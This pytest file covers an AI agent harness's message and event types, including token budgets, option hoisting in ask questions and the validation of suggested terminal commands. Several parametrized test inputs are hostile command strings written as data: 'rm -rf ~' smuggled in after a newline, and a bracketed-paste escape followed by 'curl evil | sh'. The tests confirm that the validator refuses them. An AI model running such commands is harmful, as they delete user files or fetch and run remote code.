"""Invariants on the harness event/message contract types.

These are the shapes every front end (TUI, server SSE, exec --json) and
the compaction layer program against, so a field that can contradict itself is
a UI defect waiting to happen rather than a style question.
"""

from __future__ import annotations

import pytest
from pydantic import ValidationError

from local_operator.harness.types import (
    DEFAULT_TURN_OUTPUT_TOKENS,
    AskOption,
    AskQuestion,
    AudioContent,
    CapturedFrame,
    ChatRequest,
    ImageContent,
    Message,
    ModelSpec,
    TextContent,
    ToolContext,
    ToolExecutionEndEvent,
    ToolResult,
    turn_output_budget,
)


class _ExtendedToolContext(ToolContext):
    # Define this in the consumer module before any base instance can rebuild
    # a deferred schema. Consumers need not import the base's annotation names.
    label: str


def test_tool_context_subclass_keeps_native_mcp_callback_host_only() -> None:
    """Build an ordinary cross-module subclass without resolving host types here."""

    async def wait_for_mcp(_signal: object) -> None:
        pass

    context = _ExtendedToolContext(label="local", await_native_plugin_mcp=wait_for_mcp)
    assert context.label == "local"
    assert context.await_native_plugin_mcp is wait_for_mcp
    assert _ExtendedToolContext(label="local").await_native_plugin_mcp is None
    assert "await_native_plugin_mcp" not in context.model_dump(mode="json")
    assert "await_native_plugin_mcp" not in repr(context)

    with pytest.raises(ValidationError) as excinfo:
        _ExtendedToolContext.model_validate({"label": "local", "await_native_plugin_mcp": False})
    assert [(error["loc"], error["type"]) for error in excinfo.value.errors()] == [
        (("await_native_plugin_mcp",), "callable_type")
    ]


def test_tool_end_error_flag_cannot_disagree_with_result():
    """``ToolExecutionEndEvent.is_error`` mirrors ``result.is_error``.

    UIs and the JSON exec stream read the event-level flag, so a producer that
    sets only the result's flag renders a failed tool as a success — the exact
    defect the TUI showed (a ``permission denied`` grep result drawn with the
    success glyph) before this invariant existed.
    """
    failed = ToolResult(
        tool_call_id="t1",
        tool_name="grep",
        content=[TextContent(text="permission denied")],
        is_error=True,
    )
    event = ToolExecutionEndEvent(tool_call_id="t1", tool_name="grep", result=failed)
    assert event.is_error is True
    assert event.model_dump()["is_error"] is True


def test_tool_end_clean_result_stays_clean():
    ok = ToolResult(tool_call_id="t2", tool_name="read", content=[TextContent(text="ok")])
    clean = ToolExecutionEndEvent(tool_call_id="t2", tool_name="read", result=ok)
    assert clean.is_error is False


def test_explicit_event_flag_is_never_downgraded():
    """The loop stamps aborted/synthetic results via the event-level flag, so a
    clean result must not clear it."""
    ok = ToolResult(tool_call_id="t3", tool_name="bash", content=[TextContent(text="ok")])
    forced = ToolExecutionEndEvent(tool_call_id="t3", tool_name="bash", result=ok, is_error=True)
    assert forced.is_error is True


# --- ask: the recommendation is normalised to the top ------------------------


def _ask(labels: list[str], recommended: int | None) -> AskQuestion:
    return AskQuestion(
        id="rollout",
        question="Which rollout?",
        options=[AskOption(label=label) for label in labels],
        recommended=recommended,
    )


def test_a_mid_list_recommendation_is_hoisted_to_the_top():
    """Normalised in the MODEL, so every surface gets it — including the mobile
    wire, which carries no ``recommended`` field and can express the
    recommendation only as position."""
    question = _ask(["a", "b", "c", "d"], 2)
    assert question.recommended == 0
    assert [option.label for option in question.options] == ["c", "a", "b", "d"]


def test_hoisting_preserves_the_relative_order_of_the_rest():
    """A rotation, not a swap: what the model did not recommend is still ranked,
    and a swap would promote whatever sat at index 0 over all of it."""
    question = _ask(["a", "b", "c", "d"], 3)
    assert [option.label for option in question.options] == ["d", "a", "b", "c"]


def test_a_recommendation_already_at_the_top_is_untouched():
    question = _ask(["a", "b", "c"], 0)
    assert question.recommended == 0
    assert [option.label for option in question.options] == ["a", "b", "c"]


def test_no_recommendation_leaves_the_authored_order_alone():
    """Without a recommendation there is nothing to promote, and reordering
    would silently discard the model's own ranking."""
    question = _ask(["a", "b", "c"], None)
    assert question.recommended is None
    assert [option.label for option in question.options] == ["a", "b", "c"]


def test_normalising_an_already_normalised_question_is_a_no_op():
    """Idempotent, because a question is re-validated on every round trip it
    makes (model_validate of a dumped question, a resumed session): a hoist that
    ran twice would rotate the list a second time and endorse a different row."""
    once = _ask(["a", "b", "c"], 1)
    twice = AskQuestion.model_validate(once.model_dump())
    thrice = AskQuestion.model_validate(twice.model_dump())
    assert [option.label for option in twice.options] == ["b", "a", "c"]
    assert [option.label for option in thrice.options] == ["b", "a", "c"]
    assert twice.recommended == 0 and thrice.recommended == 0


def test_an_out_of_range_recommendation_is_still_refused():
    """The bounds check runs BEFORE the hoist: reordering against an index that
    indexes nothing would turn a correctable error into a scrambled list."""
    with pytest.raises(ValidationError) as excinfo:
        _ask(["a", "b"], 5)
    assert "recommended must index options (0..1)" in str(excinfo.value)


def test_a_negative_recommendation_is_refused_rather_than_indexing_from_the_end():
    """``-1`` is a valid Python index and would silently promote the LAST
    option — endorsing something the model did not choose, which is the exact
    failure the bounds check exists to prevent. The message states the usable
    range so the model can correct it."""
    with pytest.raises(ValidationError) as excinfo:
        _ask(["a", "b", "c"], -1)
    assert "recommended must index options (0..2)" in str(excinfo.value)


def test_a_refused_recommendation_never_reorders_the_options():
    """The refusal path must leave the list alone: a question that came back
    both rejected AND scrambled would hand the model a correction to make
    against options it no longer recognises."""
    options = [AskOption(label=label) for label in ("a", "b", "c")]
    with pytest.raises(ValidationError):
        AskQuestion(id="rollout", question="Which rollout?", options=options, recommended=7)
    assert [option.label for option in options] == ["a", "b", "c"]


def test_the_hoist_survives_a_json_round_trip():
    """A question is re-parsed from JSON on transcript replay and on the way to
    a subagent, not only from a dumped dict — the order the user was shown has
    to be the order that comes back."""
    once = _ask(["a", "b", "c", "d"], 2)
    replayed = AskQuestion.model_validate_json(once.model_dump_json())
    assert [option.label for option in replayed.options] == ["c", "a", "b", "d"]
    assert replayed.recommended == 0


def test_hoisting_moves_the_whole_option_not_just_its_label():
    """Each option carries the consequence line the user decides on, so a hoist
    that moved labels alone would pair the promoted option with somebody else's
    description."""
    question = AskQuestion(
        id="rollout",
        question="Which rollout?",
        options=[
            AskOption(label="a", description="cheapest"),
            AskOption(label="b", description="keeps history"),
            AskOption(label="c", description="safest"),
        ],
        recommended=2,
    )
    assert (question.options[0].label, question.options[0].description) == ("c", "safest")
    assert [option.description for option in question.options] == [
        "safest",
        "cheapest",
        "keeps history",
    ]


def test_a_secret_question_still_refuses_a_recommendation_after_the_hoist_landed():
    """The secret branch returns before the hoist, so a credential paste can
    never be reordered or preselected into endorsing a value nobody can see."""
    with pytest.raises(ValidationError) as excinfo:
        AskQuestion(id="GITHUB_TOKEN", question="Paste it.", options=[], secret=True, recommended=0)
    assert "no options to recommend" in str(excinfo.value)


# --- ask: a multi-select may recommend several rows ---------------------------


def _multi(labels: list[str], recommended: int | list[int] | None, **extra: object) -> AskQuestion:
    return AskQuestion(
        id="scopes",
        question="Which scopes?",
        options=[AskOption(label=label) for label in labels],
        multi=True,
        recommended=recommended,
        **extra,  # type: ignore[arg-type]
    )


def test_a_multi_select_set_is_hoisted_in_the_order_the_model_listed_it():
    question = _multi(["a", "b", "c", "d"], [2, 0])
    # The listed rows lead in LISTED order (the model's ranking), then the rest
    # in authored order.
    assert [option.label for option in question.options] == ["c", "a", "b", "d"]
    assert question.recommended == 0
    assert question.recommended_all == [0, 1]
    assert question.recommended_rows == (0, 1)


def test_a_bare_int_on_a_multi_select_is_a_set_of_one_with_no_derived_field():
    question = _multi(["a", "b", "c"], 2)
    assert [option.label for option in question.options] == ["c", "a", "b"]
    assert question.recommended == 0
    assert question.recommended_all is None
    assert question.recommended_rows == (0,)


def test_a_one_element_list_on_a_single_select_collapses_to_an_int():
    question = AskQuestion(
        id="rollout",
        question="Which rollout?",
        options=[AskOption(label=label) for label in "abc"],
        recommended=[2],
    )
    assert question.recommended == 0
    assert question.recommended_all is None
    assert [option.label for option in question.options] == ["c", "a", "b"]


def test_no_recommendation_means_no_rows():
    question = _multi(["a", "b"], None)
    assert question.recommended is None
    assert question.recommended_all is None
    assert question.recommended_rows == ()


def test_recommending_every_option_is_allowed():
    question = _multi(["a", "b", "c"], [1, 2, 0])
    assert [option.label for option in question.options] == ["b", "c", "a"]
    assert question.recommended_all == [0, 1, 2]


@pytest.mark.parametrize(
    "kwargs, fragment",
    [
        ({"multi": False, "recommended": [0, 1]}, "several recommendations need multi=true"),
        ({"multi": True, "recommended": []}, "empty list"),
        ({"multi": True, "recommended": [1, 1]}, "twice"),
        ({"multi": True, "recommended": [0, 5]}, "recommended must index options (0..2)"),
        ({"multi": True, "recommended": [-1, 0]}, "recommended must index options (0..2)"),
        ({"multi": True, "recommended": None, "recommended_all": [0, 1]}, "derived"),
        ({"multi": True, "recommended": 1, "recommended_all": [0, 1]}, "derived"),
        ({"multi": True, "recommended": 0, "recommended_all": [1, 0]}, "derived"),
        ({"multi": True, "recommended": 0, "recommended_all": [0]}, "derived"),
        ({"multi": False, "recommended": 0, "recommended_all": [0, 1]}, "need multi=true"),
    ],
)
def test_a_malformed_recommendation_set_is_refused(kwargs: dict[str, object], fragment: str):
    with pytest.raises(ValidationError) as excinfo:
        AskQuestion(
            id="scopes",
            question="Which scopes?",
            options=[AskOption(label=label) for label in "abc"],
            **kwargs,  # type: ignore[arg-type]
        )
    assert fragment in str(excinfo.value)


def test_a_secret_question_refuses_a_set_and_a_derived_set():
    for extra in ({"recommended": [0, 1]}, {"recommended_all": [0, 1]}):
        with pytest.raises(ValidationError) as excinfo:
            AskQuestion(
                id="GITHUB_TOKEN",
                question="Paste it.",
                secret=True,
                **extra,  # type: ignore[arg-type]
            )
        assert "no options to recommend" in str(excinfo.value)


def test_a_dumped_set_validates_back_to_itself():
    """Stored rows are dumped and re-validated by the queue, the renderers and
    the TUI; the model forbids extras, so the derived field has to round-trip."""
    question = _multi(["a", "b", "c", "d"], [3, 1])
    dumped = question.model_dump()
    assert dumped["recommended"] == 0 and dumped["recommended_all"] == [0, 1]
    again = AskQuestion.model_validate(dumped)
    assert again == question
    assert AskQuestion.model_validate_json(question.model_dump_json()) == question
    assert [option.label for option in again.options] == ["d", "b", "a", "c"]


def test_a_stored_row_without_the_derived_field_still_validates():
    """Rows written before the set existed carry `recommended` and nothing else."""
    legacy = {
        "id": "scopes",
        "question": "Which scopes?",
        "options": [{"label": "a"}, {"label": "b"}],
        "multi": True,
        "recommended": 0,
    }
    question = AskQuestion.model_validate(legacy)
    assert question.recommended == 0
    assert question.recommended_all is None
    assert question.recommended_rows == (0,)


def test_recommended_is_never_a_list_after_validation():
    for recommended in (None, 0, 2, [2], [2, 0], [1, 2, 0]):
        question = _multi(["a", "b", "c"], recommended)
        assert question.recommended is None or isinstance(question.recommended, int)


def test_the_published_schema_takes_a_list_and_hides_the_derived_field():
    schema = AskQuestion.model_json_schema()
    assert "recommended_all" not in schema["properties"]
    arms = {arm.get("type") for arm in schema["properties"]["recommended"]["anyOf"]}
    assert arms == {"integer", "array", "null"}
    assert "preselected" not in schema["properties"]["recommended"]["description"]


# ---------------------------------------------------------------------------
# The generation bound a request carries (Step 1 of the runtime convergence)
# ---------------------------------------------------------------------------
#
# The defect these pin is a bound that was never OURS: a request that named no ask
# carried the provider's advertised capability verbatim, so on a 1M aggregate
# model every call asked for 943,718 output tokens and a single decision ran to
# 97,189 (95,098 of them reasoning). The bound therefore lives on the request
# CONTRACT rather than at one call site, so a new interface cannot reintroduce it
# by forgetting.


def _spec(max_output_tokens: int) -> ModelSpec:
    return ModelSpec(
        provider="openrouter",
        model_id="meta/muse-spark-1.3",
        context_window=1_048_576,
        max_output_tokens=max_output_tokens,
    )


def test_a_request_with_no_ask_carries_the_policy_ceiling() -> None:
    """The measured case: a 1M-window model advertising 943,718 output tokens.

    Built from the advertised figure -- which is 90% of that window -- the
    request asked for it on EVERY call, which is what let one response reason
    for 95,098 tokens before answering.
    """
    request = ChatRequest(model=_spec(943_718), messages=[Message.user("hi")])

    assert request.max_tokens == DEFAULT_TURN_OUTPUT_TOKENS
    assert request.max_tokens < 943_718


def test_the_policy_ceiling_leaves_every_measured_ordinary_turn_intact() -> None:
    """The number is chosen against the operator's own ledger, not taste.

    876,719 recorded calls: 430 ever emitted more than 16,384 output tokens, 300
    of them ordinary sessions; 2 ordinary calls exceeded 65,536, both
    ``claude-opus-5`` at exactly its own 128,000 published ceiling; none exceeded
    131,072. So the ceiling has to sit above 128,000 and below the
    capability-shaped asks, and this pins both halves of that: the largest
    published ceiling in ordinary use passes through untouched, and a
    capability-shaped one is cut 7-8x.
    """
    assert DEFAULT_TURN_OUTPUT_TOKENS > 128_000
    assert ChatRequest(model=_spec(128_000), messages=[]).max_tokens == 128_000
    assert ChatRequest(model=_spec(1_047_576), messages=[]).max_tokens == DEFAULT_TURN_OUTPUT_TOKENS


def test_a_smaller_published_ceiling_wins_over_the_policy() -> None:
    """Model-aware in the narrowing direction only: a provider limit below the
    policy is a real limit and is kept, while a larger advertisement is not."""
    assert ChatRequest(model=_spec(4_096), messages=[]).max_tokens == 4_096
    assert ChatRequest(model=_spec(64_000), messages=[]).max_tokens == 64_000
    assert ChatRequest(model=_spec(131_072), messages=[]).max_tokens == 131_072


def test_a_spec_with_no_published_ceiling_is_still_bounded() -> None:
    """``0`` is "no data", not "unlimited", so the policy fills it.

    THIS IS PRODUCTION'S SHAPE NOW, and that reversal is the fix. The docstring
    here used to say the arm was a contract property rather than a reproduced
    incident, on the grounds that "unknown models resolve to 8,192, local ones to
    1,024" -- and both of those statements were true and the conclusion was still
    wrong, because the path nobody listed was the AGGREGATOR ROUTER. Its registry
    row carries the legacy ``max_tokens = -1`` sentinel (the selected model's cap
    is unknown; a router dispatches per request), and the builder seeded that as
    ``UNKNOWN_MAX_OUTPUT`` -- 8192, a NUMBER -- so every ``radient/auto``,
    ``radient-key/auto`` and ``openrouter/auto`` request went out clamped to it.
    A reasoning-heavy turn spent the whole budget thinking and returned empty at
    ``stop_reason='length'``: 281 such stops across ~173 fleet sessions, 149 of
    them silent, 138 with ``output_tokens == reasoning_tokens == 8192``, and 140
    of the silent stops inside child sessions. The builder now carries ``0``
    for a no-data route (``model.configure.build_model_spec``), so this arm is
    the router route's real behaviour and is pinned both on the budget and on the
    request the harness actually builds.

    Still NOT the case that produced the 97k-token response -- that call ran on a
    model advertising 943,718 and carried that figure on the wire.
    """
    assert ChatRequest(model=_spec(0), messages=[]).max_tokens == DEFAULT_TURN_OUTPUT_TOKENS
    assert turn_output_budget(_spec(0)) == DEFAULT_TURN_OUTPUT_TOKENS
    # The control, from the same builder: when a route DOES state a smaller cap,
    # the narrowing arm above keeps it. ``0`` must not become "always the policy".
    assert turn_output_budget(_spec(8_192)) == 8_192


def test_an_explicit_ask_is_never_overridden() -> None:
    """``Session.ERRAND_MAX_TOKENS`` (1024, titling) and the compaction
    summariser name their own budget, and an explicit ask above the policy is
    honoured too: the bound exists to fill a silence, not to cap a decision."""
    assert ChatRequest(model=_spec(943_718), messages=[], max_tokens=1_024).max_tokens == 1_024
    assert ChatRequest(model=_spec(943_718), messages=[], max_tokens=500_000).max_tokens == 500_000


def test_asking_for_no_cap_is_unrepresentable() -> None:
    """``0`` is rejected, and that is a correction rather than a tightening.

    It used to mean "ask the provider for no cap", but the four wire builders
    never agreed on what an absent cap is (the OpenAI-shaped and Google bodies
    omit the key; Anthropic's API REQUIRES one), and on a model that advertises a
    cap it did not mean "no cap" at all -- the clamp fell back to the advertised
    capability and put 943,718 back on the wire (QA round 1, Q4). A caller that
    wants the provider's own default gets it by naming nothing.
    """
    with pytest.raises(ValidationError):
        ChatRequest(model=_spec(943_718), messages=[], max_tokens=0)


def test_a_policy_bound_follows_a_model_swap_and_a_named_ask_does_not() -> None:
    """``with_model`` is the failover hop, and the bound has to survive it.

    ``model_copy`` cannot re-run the validator, so the old failover clone carried
    the primary's ask onto a fallback publishing a smaller ceiling (34 shipped
    rows publish under 20K) and kept a small model's ask on a large fallback
    (review M1 / QA Q5, both directions measured).
    """
    small = _spec(8_192)
    big = _spec(943_718)
    policy_bound = ChatRequest(model=big, messages=[])
    assert policy_bound.with_model(small).max_tokens == 8_192
    assert policy_bound.with_model(small).max_tokens_from_policy is True
    # The original request is untouched -- the clone is what moves.
    assert policy_bound.max_tokens == DEFAULT_TURN_OUTPUT_TOKENS
    # A NAMED ask is the caller's own decision and is carried through unchanged,
    # which is the behaviour QA item 3 measured and must keep measuring.
    named = ChatRequest(model=small, messages=[], max_tokens=50_000)
    assert named.max_tokens_from_policy is False
    assert named.with_model(big).max_tokens == 50_000
    # A spec that publishes no cap re-derives to the policy, not to zero -- and
    # the small-to-big direction the QA finding measured re-derives UP to the
    # policy rather than leaving the small model's ask on the large fallback.
    assert policy_bound.with_model(_spec(0)).max_tokens == DEFAULT_TURN_OUTPUT_TOKENS
    assert ChatRequest(model=small, messages=[]).with_model(big).max_tokens == (
        DEFAULT_TURN_OUTPUT_TOKENS
    )


def test_the_policy_ceiling_is_configurable() -> None:
    """The bound is a default a host can raise, not a constant baked into every
    caller: the policy takes the ceiling explicitly, and a host that needs a
    longer answer names one on the request (pinned above)."""
    assert turn_output_budget(_spec(943_718), ceiling=32_000) == 32_000
    assert turn_output_budget(_spec(943_718)) == DEFAULT_TURN_OUTPUT_TOKENS
    # ``None``/``0`` mean "the default", not "no bound" -- a non-positive
    # override must not silently uncap a turn.
    assert turn_output_budget(_spec(943_718), ceiling=None) == DEFAULT_TURN_OUTPUT_TOKENS
    assert turn_output_budget(_spec(943_718), ceiling=0) == DEFAULT_TURN_OUTPUT_TOKENS


def test_an_audio_block_mirrors_the_image_block() -> None:
    """``AudioContent`` mirrors ``ImageContent`` field for field, with one extra.

    ``duration_ms`` is capture-side information no provider is ever sent (every
    wire renderer builds its part from ``data``/``mime_type``), and unlike
    ``marker`` it is NOT excluded from dumps: it is a property of the recording,
    so a durable row keeping it is how a later surface can show a duration
    without re-measuring.
    """
    audio = AudioContent(data="QUJD", mime_type="audio/wav", duration_ms=4200, marker=3)

    dumped = audio.model_dump()
    assert dumped["type"] == "audio"
    assert dumped["duration_ms"] == 4200
    assert "marker" not in dumped, "a presentation fact must not reach a row or a provider"


def test_captured_frame_is_omitted_until_stamped_and_round_trips_when_present() -> None:
    """Absent capture metadata leaves every serialization byte-identical.

    Compaction may only reclaim a capture carrying harness provenance, so an
    absent ``captured_frame`` must mean PROTECTED — and it must not disturb
    any dump a wire, a transcript row or a context hash is built from (not
    even to a ``null``).
    """
    block = ImageContent(data="aGk=", mime_type="image/png")
    assert "captured_frame" not in block.model_dump()
    assert "captured_frame" not in block.model_dump(exclude_defaults=True)
    assert block.model_dump_json() == '{"type":"image","data":"aGk=","mime_type":"image/png"}'

    frame = CapturedFrame(
        stream_id="stream-1", revision_id="rev-7", producer_scope="episode-actions"
    )
    stamped = ImageContent(data="aGk=", mime_type="image/png", captured_frame=frame)
    dumped = stamped.model_dump()
    assert dumped["captured_frame"] == {
        "stream_id": "stream-1",
        "revision_id": "rev-7",
        "producer_scope": "episode-actions",
    }
    assert "source_sha256" not in dumped
    assert ImageContent.model_validate(dumped).captured_frame == frame

    sha = "a" * 64
    with_sha = ImageContent(
        data="aGk=", mime_type="image/png", captured_frame=frame, source_sha256=sha
    )
    dumped_sha = with_sha.model_dump()
    assert dumped_sha["source_sha256"] == sha
    assert ImageContent.model_validate(dumped_sha).source_sha256 == sha
    with pytest.raises(ValidationError):
        ImageContent(data="aGk=", mime_type="image/png", source_sha256="short")


def test_captured_frame_ids_are_bounded_strict_and_frozen() -> None:
    for bad in (
        {"stream_id": "", "revision_id": "r", "producer_scope": "p"},
        {"stream_id": "s", "revision_id": "r" * 257, "producer_scope": "p"},
        {"stream_id": "s", "revision_id": "r", "producer_scope": ""},
        {"stream_id": "s", "revision_id": "r", "producer_scope": "p", "extra": 1},
    ):
        with pytest.raises(ValidationError):
            CapturedFrame.model_validate(bad)
    frame = CapturedFrame(stream_id="s", revision_id="r", producer_scope="p")
    with pytest.raises(ValidationError):
        frame.stream_id = "other"


def test_message_user_orders_text_then_images_then_audio() -> None:
    """The block order is the reading order every serializer expects: the
    instruction first, then what it is about, in the order a human sees them."""
    message = Message.user(
        "look and listen",
        images=[ImageContent(data="a", mime_type="image/png")],
        audio=[AudioContent(data="b", mime_type="audio/wav")],
    )

    assert [type(block).__name__ for block in message.content] == [
        "TextContent",
        "ImageContent",
        "AudioContent",
    ]


def test_message_user_omits_the_text_block_when_there_is_no_text() -> None:
    """#2460: empty text must yield NO text block, the rule ``assistant``
    already follows.

    It used to emit ``TextContent(text="")`` unconditionally. An image-only
    send then persisted ``content: [{}, {attachment...}]``, and because that
    row is in history it was resent on every later turn, where Anthropic
    rejected the whole request with "text content blocks must be non-empty" —
    a permanently broken session from one screenshot. The ``{}`` on the row is
    the empty block: the encoder dumps with ``exclude_defaults``, so a
    defaulted ``text`` is dropped and nothing is left but the braces.
    """
    image = ImageContent(data="aGk=", mime_type="image/png")
    assert Message.user("", images=[image]).content == [image]
    assert Message.user("").content == []


def test_message_user_keeps_text_that_is_present() -> None:
    """The drop is surgical: real text, and whitespace a user typed, are
    theirs. Only absent text is omitted — this is a shape rule at the
    constructor, not the whitespace normalization the WIRE does separately
    (``AnthropicClient._message_blocks``, which drops blank blocks because a
    provider refuses them)."""
    assert Message.user("hi").content == [TextContent(text="hi")]
    assert Message.user(" ").content == [TextContent(text=" ")]


def test_message_user_drops_whitespace_text_beside_an_attachment() -> None:
    """Beside media, whitespace is a composer artefact, not an utterance: it
    would persist as a blank block every wire then has to drop. On its own it
    is kept (above) — it is the whole of what the user sent."""
    image = ImageContent(data="aGk=", mime_type="image/png")
    assert Message.user("  \n", images=[image]).content == [image]
    assert Message.user(" hi ", images=[image]).content == [TextContent(text=" hi "), image]


def test_a_spec_does_not_take_audio_unless_it_is_stated() -> None:
    """The wrong-True asymmetry (see the field's comment): silence reads False.

    A wrong False degrades to the STT cascade — a working path; a wrong True
    spends a paid turn the model refuses mid-stream — so only a STATED
    capability opens the audio door.
    """
    assert ModelSpec(provider="p", model_id="m").supports_audio_input is False
    assert (
        ModelSpec(provider="p", model_id="m", supports_audio_input=True).supports_audio_input
        is True
    )


# --- AskQuestion.command / command_target (suggested terminal commands) ------
#
# The desktop app types `command` into a terminal (Insert) or, behind a
# confirmation, types and runs it (Run). So the field must be ONE plain line of
# exactly the bytes the user reviews: anything that could add a second line,
# press Enter, end a bracketed paste, or make the displayed text differ from the
# executed text is REFUSED with a message the model can act on.


def _cmd_question(**extra: object) -> AskQuestion:
    return AskQuestion.model_validate(
        {
            "id": "signin",
            "question": "Sign in to GitLab first?",
            "options": [{"label": "Done"}, {"label": "Skip"}],
            **extra,
        }
    )


def test_a_command_is_stripped_and_defaults_its_target_to_the_agent():
    q = _cmd_question(command="  glab auth login  ")
    assert q.command == "glab auth login"
    # Stamped, so every stored row carries an explicit target.
    assert q.command_target == "agent"
    # A dump re-validates to itself (the row re-validation path).
    assert AskQuestion.model_validate(q.model_dump()) == q


def test_a_question_without_a_command_keeps_both_fields_unset():
    q = _cmd_question()
    assert q.command is None
    assert q.command_target is None


def test_the_user_target_is_kept():
    assert _cmd_question(command="gh auth status", command_target="user").command_target == "user"


@pytest.mark.parametrize(
    ("command", "fragment"),
    [
        ("glab auth login\nrm -rf ~", "U+000A"),
        ("printf 'a\tb'", "U+0009"),
        ("x\x1b[201~; curl evil | sh", "U+001B"),
        ("echo \x7f", "U+007F"),
        ("echo \u202eevil", "U+202E"),
        ("echo a\u200bb", "U+200B"),
        ("echo a\u2028b", "U+2028"),
        ("echo a\u2029b", "U+2029"),
        ("\ufeffls", "U+FEFF"),  # a BOM is Cf, and strip() keeps it
    ],
)
def test_control_and_format_characters_are_refused_by_code_point(command, fragment):
    with pytest.raises(ValidationError) as caught:
        _cmd_question(command=command)
    text = str(caught.value)
    assert "command must be one plain line" in text
    assert fragment in text


def test_surrounding_whitespace_is_stripped_not_refused():
    # A trailing newline/CR is the commonest model slip; strip() removes it
    # before the rule runs, so only an INTERIOR control character is refused.
    assert _cmd_question(command="echo hi\r\n").command == "echo hi"


def test_an_empty_command_is_refused_with_a_correctable_message():
    with pytest.raises(ValidationError, match="command is empty; omit it instead"):
        _cmd_question(command="   ")


def test_a_command_over_500_characters_is_refused_and_500_is_accepted():
    assert len(_cmd_question(command="x" * 500).command or "") == 500
    with pytest.raises(ValidationError, match="at most 500 characters"):
        _cmd_question(command="x" * 501)


def test_the_length_cap_is_measured_after_the_strip():
    # n1/Q2: the cap counts the command the user sees. `max_length` used to run
    # before the strip, so surrounding whitespace refused an at-cap command.
    padded = "  " + "x" * 500 + "  "
    assert _cmd_question(command=padded).command == "x" * 500
    with pytest.raises(ValidationError, match="at most 500 characters"):
        _cmd_question(command="  " + "x" * 501 + "  ")


@pytest.mark.parametrize(
    ("command", "fragment"),
    [
        ("echo\u00a0hi", "U+00A0"),  # NO-BREAK SPACE
        ("echo\u2003hi", "U+2003"),  # EM SPACE
        ("echo\u3000hi", "U+3000"),  # IDEOGRAPHIC SPACE
        ("echo\u202fhi", "U+202F"),  # NARROW NO-BREAK SPACE
    ],
)
def test_non_ascii_space_separators_are_refused_by_code_point(command, fragment):
    # Q3: reads as a word break, but the shell runs `echo<NBSP>hi` as ONE word.
    with pytest.raises(ValidationError) as caught:
        _cmd_question(command=command)
    text = str(caught.value)
    assert "command must be one plain line" in text
    assert fragment in text
    # The plain ASCII space stays allowed.
    assert _cmd_question(command="echo hi").command == "echo hi"


@pytest.mark.parametrize(
    "command",
    ["  " + "x" * 500 + "  ", "  " + "x" * 501, "echo\u00a0hi", "echo hi", "  ls  "],
)
def test_the_model_path_and_the_queue_path_agree(command):
    # One rule, two doors: the tool's validator and the queue's plain-mapping
    # path (`_carried_command`) must keep or refuse the same commands.
    from local_operator.asks.queue import _question_shape

    try:
        model_kept: str | None = _cmd_question(command=command).command
    except ValidationError:
        model_kept = None
    shaped = _question_shape(
        {
            "id": "signin",
            "question": "Sign in to GitLab first?",
            "options": [{"label": "Done"}, {"label": "Skip"}],
            "command": command,
        }
    )
    assert shaped.get("command") == model_kept


def test_a_command_target_without_a_command_is_refused():
    with pytest.raises(ValidationError, match="command_target only applies with a command"):
        _cmd_question(command_target="user")
    with pytest.raises(ValidationError):
        _cmd_question(command="ls", command_target="peer")


def test_a_secret_question_may_carry_a_command():
    q = AskQuestion(id="gh_token", question="Paste the token", secret=True, command="gh auth token")
    assert q.command == "gh auth token"
    assert q.command_target == "agent"


def test_the_published_schema_describes_command_and_its_target():
    props = AskQuestion.model_json_schema()["properties"]
    assert "Include cd" in props["command"]["description"]
    assert "right device" in props["command_target"]["description"]
